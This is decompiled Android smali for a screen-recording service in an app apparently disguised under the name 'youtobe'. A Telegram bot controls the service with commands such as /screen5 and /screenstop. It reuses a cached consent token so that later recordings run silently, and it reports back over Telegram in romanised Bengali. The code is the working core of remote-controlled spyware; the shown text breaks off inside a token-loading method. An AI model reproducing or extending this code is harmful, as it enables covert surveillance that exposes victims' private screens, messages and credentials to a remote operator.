###### Class com.youtobe.app.ScreenRecordService (com.youtobe.app.ScreenRecordService)
.class public Lcom/youtobe/app/ScreenRecordService;
.super Landroid/app/Service;
.source "ScreenRecordService.java"


# static fields
.field private static final EX:Ljava/util/concurrent/ExecutorService;

.field private static final LOCK:Ljava/lang/Object;

.field private static volatile busy:Z

.field private static volatile current:Lcom/youtobe/app/ScreenRecordService;

.field private static h:Landroid/os/Handler;

.field private static ht:Landroid/os/HandlerThread;

.field private static volatile liveProjection:Landroid/media/projection/MediaProjection;

.field private static volatile liveVd:Landroid/hardware/display/VirtualDisplay;

.field private static volatile shuttingDown:Z


# instance fields
.field private dur:I

.field private finished:Z

.field private mp:Landroid/media/projection/MediaProjection;

.field private mr:Landroid/media/MediaRecorder;

.field private outFile:Ljava/io/File;

.field private retried:Z


# direct methods
.method public static synthetic $r8$lambda$TuLeWB2jEKRBaf7WU0LPpWi6UW0(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 1

    invoke-direct {p0}, Lcom/youtobe/app/ScreenRecordService;->checkFrames()V

    return-void
.end method

.method static constructor <clinit>()V
    .registers 1

    .line 40
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    .line 41
    new-instance v0, Ljava/lang/Object;

    invoke-direct {v0}, Ljava/lang/Object;-><init>()V

    sput-object v0, Lcom/youtobe/app/ScreenRecordService;->LOCK:Ljava/lang/Object;

    return-void
.end method

.method public constructor <init>()V
    .registers 1

    .line 38
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    return-void
.end method

.method static synthetic access$000(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 1

    .line 38
    invoke-direct {p0}, Lcom/youtobe/app/ScreenRecordService;->onProjectionStopped()V

    return-void
.end method

.method private askConsent(I)V
    .registers 4

    .line 439
    :try_start_0
    sput p1, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    .line 440
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/ConsentActivity;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const/high16 v1, 0x10000000

    .line 441
    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 442
    const-string v1, "dur"

    invoke-virtual {v0, v1, p1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 443
    invoke-virtual {p0, v0}, Lcom/youtobe/app/ScreenRecordService;->startActivity(Landroid/content/Intent;)V
    :try_end_16
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_16} :catch_17

    return-void

    :catch_17
    move-exception p0

    .line 445
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "askConsent fail: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method private attachSurface(Landroid/view/Surface;III)V
    .registers 15
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 333
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    if-eqz v1, :cond_25

    .line 336
    :try_start_4
    invoke-virtual {v1, p1}, Landroid/hardware/display/VirtualDisplay;->setSurface(Landroid/view/Surface;)V

    .line 337
    const-string v0, "live VirtualDisplay reuse (setSurface) \u2705"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_c
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_c} :catch_d

    return-void

    :catch_d
    move-exception v0

    .line 340
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "setSurface fail: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 342
    :try_start_1f
    invoke-virtual {v1}, Landroid/hardware/display/VirtualDisplay;->release()V
    :try_end_22
    .catch Ljava/lang/Exception; {:try_start_1f .. :try_end_22} :catch_22

    :catch_22
    const/4 v0, 0x0

    .line 345
    sput-object v0, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    .line 348
    :cond_25
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mp:Landroid/media/projection/MediaProjection;

    const/4 v8, 0x0

    .line 349
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->bg()Landroid/os/Handler;

    move-result-object v9

    .line 348
    const-string v2, "YoutobeRec"

    const/16 v6, 0x10

    move-object v7, p1

    move v3, p2

    move v4, p3

    move v5, p4

    invoke-virtual/range {v1 .. v9}, Landroid/media/projection/MediaProjection;->createVirtualDisplay(Ljava/lang/String;IIIILandroid/view/Surface;Landroid/hardware/display/VirtualDisplay$Callback;Landroid/os/Handler;)Landroid/hardware/display/VirtualDisplay;

    move-result-object p0

    if-eqz p0, :cond_42

    .line 351
    sput-object p0, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    .line 352
    const-string p0, "VirtualDisplay toiri \u2705"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    .line 350
    :cond_42
    new-instance p0, Ljava/lang/IllegalStateException;

    const-string p1, "createVirtualDisplay null"

    invoke-direct {p0, p1}, Ljava/lang/IllegalStateException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

.method private beginRecorder()V
    .registers 10
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 289
    new-instance v0, Landroid/util/DisplayMetrics;

    invoke-direct {v0}, Landroid/util/DisplayMetrics;-><init>()V

    .line 290
    const-string v1, "window"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/ScreenRecordService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/view/WindowManager;

    .line 291
    invoke-interface {v1}, Landroid/view/WindowManager;->getDefaultDisplay()Landroid/view/Display;

    move-result-object v1

    .line 292
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1e

    if-lt v2, v3, :cond_1d

    if-eqz v1, :cond_1d

    .line 293
    invoke-virtual {v1, v0}, Landroid/view/Display;->getRealMetrics(Landroid/util/DisplayMetrics;)V

    goto :goto_22

    :cond_1d
    if-eqz v1, :cond_22

    .line 295
    invoke-virtual {v1, v0}, Landroid/view/Display;->getMetrics(Landroid/util/DisplayMetrics;)V

    .line 297
    :cond_22
    :goto_22
    iget v1, v0, Landroid/util/DisplayMetrics;->widthPixels:I

    const/16 v2, 0x2d0

    invoke-static {v1, v2}, Ljava/lang/Math;->min(II)I

    move-result v1

    .line 298
    rem-int/lit8 v3, v1, 0x2

    sub-int/2addr v1, v3

    .line 299
    iget v3, v0, Landroid/util/DisplayMetrics;->heightPixels:I

    mul-int/2addr v3, v1

    const/4 v4, 0x1

    iget v5, v0, Landroid/util/DisplayMetrics;->widthPixels:I

    invoke-static {v4, v5}, Ljava/lang/Math;->max(II)I

    move-result v4

    div-int/2addr v3, v4

    .line 300
    rem-int/lit8 v4, v3, 0x2

    sub-int/2addr v3, v4

    const/4 v4, 0x2

    if-lt v1, v4, :cond_43

    if-ge v3, v4, :cond_41

    goto :goto_43

    :cond_41
    move v2, v1

    goto :goto_45

    :cond_43
    :goto_43
    const/16 v3, 0x500

    .line 306
    :goto_45
    new-instance v1, Ljava/io/File;

    invoke-virtual {p0}, Lcom/youtobe/app/ScreenRecordService;->getCacheDir()Ljava/io/File;

    move-result-object v5

    new-instance v6, Ljava/lang/StringBuilder;

    const-string v7, "screen_"

    invoke-direct {v6, v7}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v7

    invoke-virtual {v6, v7, v8}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v7, ".mp4"

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-direct {v1, v5, v6}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    iput-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->outFile:Ljava/io/File;

    .line 307
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v5, 0x1f

    if-lt v1, v5, :cond_75

    .line 308
    new-instance v1, Landroid/media/MediaRecorder;

    invoke-direct {v1, p0}, Landroid/media/MediaRecorder;-><init>(Landroid/content/Context;)V

    iput-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    goto :goto_7c

    .line 310
    :cond_75
    new-instance v1, Landroid/media/MediaRecorder;

    invoke-direct {v1}, Landroid/media/MediaRecorder;-><init>()V

    iput-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    .line 312
    :goto_7c
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {v1, v4}, Landroid/media/MediaRecorder;->setVideoSource(I)V

    .line 313
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {v1, v4}, Landroid/media/MediaRecorder;->setOutputFormat(I)V

    .line 314
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {v1, v4}, Landroid/media/MediaRecorder;->setVideoEncoder(I)V

    .line 315
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {v1, v2, v3}, Landroid/media/MediaRecorder;->setVideoSize(II)V

    .line 316
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    const/16 v4, 0x14

    invoke-virtual {v1, v4}, Landroid/media/MediaRecorder;->setVideoFrameRate(I)V

    .line 317
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    const v4, 0x3d0900

    invoke-virtual {v1, v4}, Landroid/media/MediaRecorder;->setVideoEncodingBitRate(I)V

    .line 318
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    iget-object v4, p0, Lcom/youtobe/app/ScreenRecordService;->outFile:Ljava/io/File;

    invoke-virtual {v4}, Ljava/io/File;->getPath()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v1, v4}, Landroid/media/MediaRecorder;->setOutputFile(Ljava/lang/String;)V

    .line 319
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {v1}, Landroid/media/MediaRecorder;->prepare()V

    .line 320
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v4, "MediaRecorder prepared "

    invoke-direct {v1, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v4, "x"

    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 322
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {v1}, Landroid/media/MediaRecorder;->getSurface()Landroid/view/Surface;

    move-result-object v1

    .line 323
    iget v0, v0, Landroid/util/DisplayMetrics;->densityDpi:I

    invoke-direct {p0, v1, v2, v3, v0}, Lcom/youtobe/app/ScreenRecordService;->attachSurface(Landroid/view/Surface;III)V

    .line 324
    iget-object p0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    invoke-virtual {p0}, Landroid/media/MediaRecorder;->start()V

    return-void
.end method

.method private static declared-synchronized bg()Landroid/os/Handler;
    .registers 3

    const-class v0, Lcom/youtobe/app/ScreenRecordService;

    monitor-enter v0

    .line 100
    :try_start_3
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->ht:Landroid/os/HandlerThread;

    if-eqz v1, :cond_d

    invoke-virtual {v1}, Landroid/os/HandlerThread;->isAlive()Z

    move-result v1

    if-nez v1, :cond_26

    .line 101
    :cond_d
    new-instance v1, Landroid/os/HandlerThread;

    const-string v2, "YoutobeRec"

    invoke-direct {v1, v2}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    sput-object v1, Lcom/youtobe/app/ScreenRecordService;->ht:Landroid/os/HandlerThread;

    .line 102
    invoke-virtual {v1}, Landroid/os/HandlerThread;->start()V

    .line 103
    new-instance v1, Landroid/os/Handler;

    sget-object v2, Lcom/youtobe/app/ScreenRecordService;->ht:Landroid/os/HandlerThread;

    invoke-virtual {v2}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v2

    invoke-direct {v1, v2}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    sput-object v1, Lcom/youtobe/app/ScreenRecordService;->h:Landroid/os/Handler;

    .line 105
    :cond_26
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->h:Landroid/os/Handler;
    :try_end_28
    .catchall {:try_start_3 .. :try_end_28} :catchall_2a

    monitor-exit v0

    return-object v1

    :catchall_2a
    move-exception v1

    :try_start_2b
    monitor-exit v0
    :try_end_2c
    .catchall {:try_start_2b .. :try_end_2c} :catchall_2a

    throw v1
.end method

.method private checkFrames()V
    .registers 5

    .line 244
    iget-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->finished:Z

    if-nez v0, :cond_90

    sget-boolean v0, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    if-eqz v0, :cond_90

    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-nez v0, :cond_e

    goto/16 :goto_90

    .line 245
    :cond_e
    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->outFile:Ljava/io/File;

    if-nez v0, :cond_15

    const-wide/16 v0, 0x0

    goto :goto_19

    :cond_15
    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v0

    :goto_19
    const-wide/16 v2, 0x400

    cmp-long v2, v0, v2

    if-ltz v2, :cond_20

    goto :goto_90

    .line 247
    :cond_20
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "frame check: output khub choto ("

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0, v1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v0, " bytes)"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 248
    iget-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->retried:Z

    if-eqz v0, :cond_40

    .line 250
    const-string p0, "frame check: rebuild er por o choto \u2014 video khali hote pare"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    :cond_40
    const/4 v0, 0x1

    .line 253
    iput-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->retried:Z

    .line 255
    :try_start_43
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-eqz v1, :cond_4a

    invoke-virtual {v1}, Landroid/media/MediaRecorder;->stop()V
    :try_end_4a
    .catch Ljava/lang/Exception; {:try_start_43 .. :try_end_4a} :catch_4a

    .line 259
    :catch_4a
    :cond_4a
    :try_start_4a
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-eqz v1, :cond_51

    invoke-virtual {v1}, Landroid/media/MediaRecorder;->release()V
    :try_end_51
    .catch Ljava/lang/Exception; {:try_start_4a .. :try_end_51} :catch_51

    :catch_51
    :cond_51
    const/4 v1, 0x0

    .line 262
    iput-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    .line 264
    :try_start_54
    iget-object v2, p0, Lcom/youtobe/app/ScreenRecordService;->outFile:Ljava/io/File;

    if-eqz v2, :cond_5b

    invoke-virtual {v2}, Ljava/io/File;->delete()Z
    :try_end_5b
    .catch Ljava/lang/Exception; {:try_start_54 .. :try_end_5b} :catch_5b

    .line 267
    :catch_5b
    :cond_5b
    sget-object v2, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    if-eqz v2, :cond_66

    .line 269
    :try_start_5f
    sget-object v2, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    invoke-virtual {v2}, Landroid/hardware/display/VirtualDisplay;->release()V
    :try_end_64
    .catch Ljava/lang/Exception; {:try_start_5f .. :try_end_64} :catch_64

    .line 272
    :catch_64
    sput-object v1, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;

    .line 275
    :cond_66
    :try_start_66
    invoke-direct {p0}, Lcom/youtobe/app/ScreenRecordService;->beginRecorder()V

    .line 276
    const-string v1, "display rebuild \u2705 \u2014 abar try cholche"

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_6e
    .catch Ljava/lang/Exception; {:try_start_66 .. :try_end_6e} :catch_6f

    goto :goto_90

    :catch_6f
    move-exception v1

    .line 279
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "display rebuild FAIL: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    const/4 v1, 0x0

    .line 280
    sput-boolean v1, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    .line 281
    iput-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->finished:Z

    .line 282
    sget-object p0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/ScreenRecordService$3;

    invoke-direct {v0}, Lcom/youtobe/app/ScreenRecordService$3;-><init>()V

    invoke-interface {p0, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    :cond_90
    :goto_90
    return-void
.end method

.method public static endSession()V
    .registers 2

    const/4 v0, 0x1

    .line 87
    sput-boolean v0, Lcom/youtobe/app/ScreenRecordService;->shuttingDown:Z

    .line 88
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->resetSession()V

    .line 89
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->current:Lcom/youtobe/app/ScreenRecordService;

    if-eqz v0, :cond_12

    .line 92
    :try_start_a
    const-string v1, "\ud83d\udd34 Screen capture session bondo"

    invoke-direct {v0, v1}, Lcom/youtobe/app/ScreenRecordService;->notify1(Ljava/lang/String;)V

    .line 93
    invoke-virtual {v0}, Lcom/youtobe/app/ScreenRecordService;->stopSelf()V
    :try_end_12
    .catch Ljava/lang/Exception; {:try_start_a .. :try_end_12} :catch_12

    :catch_12
    :cond_12
    return-void
.end method

.method private declared-synchronized finishRecording(Ljava/lang/String;)V
    .registers 5

    monitor-enter p0

    .line 356
    :try_start_1
    iget-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->finished:Z
    :try_end_3
    .catchall {:try_start_1 .. :try_end_3} :catchall_3e

    if-eqz v0, :cond_7

    monitor-exit p0

    return-void

    :cond_7
    const/4 v0, 0x1

    .line 357
    :try_start_8
    iput-boolean v0, p0, Lcom/youtobe/app/ScreenRecordService;->finished:Z
    :try_end_a
    .catchall {:try_start_8 .. :try_end_a} :catchall_3e

    .line 359
    :try_start_a
    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_11

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->stop()V
    :try_end_11
    .catch Ljava/lang/Exception; {:try_start_a .. :try_end_11} :catch_11
    .catchall {:try_start_a .. :try_end_11} :catchall_3e

    .line 363
    :catch_11
    :cond_11
    :try_start_11
    iget-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_18

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V
    :try_end_18
    .catch Ljava/lang/Exception; {:try_start_11 .. :try_end_18} :catch_18
    .catchall {:try_start_11 .. :try_end_18} :catchall_3e

    :catch_18
    :cond_18
    const/4 v0, 0x0

    .line 366
    :try_start_19
    iput-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->mr:Landroid/media/MediaRecorder;

    .line 369
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveVd:Landroid/hardware/display/VirtualDisplay;
    :try_end_1d
    .catchall {:try_start_19 .. :try_end_1d} :catchall_3e

    if-eqz v1, :cond_22

    .line 372
    :try_start_1f
    invoke-virtual {v1, v0}, Landroid/hardware/display/VirtualDisplay;->setSurface(Landroid/view/Surface;)V
    :try_end_22
    .catch Ljava/lang/Exception; {:try_start_1f .. :try_end_22} :catch_22
    .catchall {:try_start_1f .. :try_end_22} :catchall_3e

    :catch_22
    :cond_22
    const/4 v1, 0x0

    .line 376
    :try_start_23
    sput-boolean v1, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    .line 378
    sget-object v1, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    if-eqz v1, :cond_2e

    .line 379
    const-string v1, "\ud83d\udfe2 Screen capture ready \u2014 /screen command dile AUTO record"

    invoke-direct {p0, v1}, Lcom/youtobe/app/ScreenRecordService;->notify1(Ljava/lang/String;)V

    .line 382
    :cond_2e
    iget-object v1, p0, Lcom/youtobe/app/ScreenRecordService;->outFile:Ljava/io/File;

    .line 383
    iput-object v0, p0, Lcom/youtobe/app/ScreenRecordService;->outFile:Ljava/io/File;

    .line 384
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v2, Lcom/youtobe/app/ScreenRecordService$2;

    invoke-direct {v2, p0, v1, p1}, Lcom/youtobe/app/ScreenRecordService$2;-><init>(Lcom/youtobe/app/ScreenRecordService;Ljava/io/File;Ljava/lang/String;)V

    invoke-interface {v0, v2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_3c
    .catchall {:try_start_23 .. :try_end_3c} :catchall_3e

    .line 388
    monitor-exit p0

    return-void

    :catchall_3e
    move-exception p1

    :try_start_3f
    monitor-exit p0
    :try_end_40
    .catchall {:try_start_3f .. :try_end_40} :catchall_3e

    throw p1
.end method

.method public static hasLiveSession()Z
    .registers 1

    .line 68
    sget-object v0, Lcom/youtobe/app/ScreenRecordService;->liveProjection:Landroid/media/projection/MediaProjection;

    if-eqz v0, :cond_6

    const/4 v0, 0x1

    return v0

    :cond_6
    const/4 v0, 0x0

    return v0
.end method

.method public static isBusy()Z
    .registers 1

    .line 72
    sget-boolean v0, Lcom/youtobe/app/ScreenRecordService;->busy:Z

    return v0
.end method

.method static synthetic lambda$checkFrames$9()V
    .registers 2

    .line 282
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\u26a0\ufe0f Screen frame swap fail \u2014 ei video khali hote pare\nSession alive ache, abar /screen5 dile try korbe"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onProjectionStopped$12()V
    .registers 2

    .line 457
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\ud83d\uded1 Screen capture session bondo \u2014 next /screen5 e abar consent lagbe"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onRecordFail$11(Ljava/lang/String;)V
    .registers 4

    .line 428
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Record shuru hoy nai: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udcf9 Session ar alive nei \u2014 consent dialog khulche, ek tap korun"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onStartCommand$1()V
    .registers 2

    .line 144
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\u274c Consent data pouchhe nai \u2014 abar /screen5 din"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onStartCommand$2()V
    .registers 2

    .line 152
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\u23f3 Ekta record already cholche \u2014 /screenstop diye bondo korte paren"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onStartCommand$3()V
    .registers 2

    .line 166
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\ud83d\udcf9 Screen capture session nai \u2014 /screen5 diye ekbar consent din"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onStartCommand$4()V
    .registers 2

    .line 192
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\ud83d\udcf9 Cache token ar kaj korche na (Android single-use rule)\nConsent dialog khulche \u2014 ekbar \'Start Now\' tap korun"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onStartCommand$5()V
    .registers 2

    .line 209
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\u2705 Screen capture authorized!\nEkhon theke /screen5, /screen30, /screen60 \u2014\nkono consent dialog ba tap chara AUTO record hobe \ud83c\udfac"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$stopNow$0(Lcom/youtobe/app/ScreenRecordService;)V
    .registers 2

    .line 81
    const-string v0, "\u23f9 Telegram theke bondo kora hoyeche"

    invoke-direct {p0, v0}, Lcom/youtobe/app/ScreenRecordService;->finishRecording(Ljava/lang/String;)V

    return-void
.end method

.method static loadToken(Landroid/content/Context;[I)Landroid/content/Intent;
    .registers 7

    const/4 v0, 0x0

    .line 531
    :try_start_1
    const-string v1, "guardian"

    const/4 v2, 0x0

    invoke-virtual {p0, v1, v2}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object p0

    .line 533
    const-string v1, "proj_token"

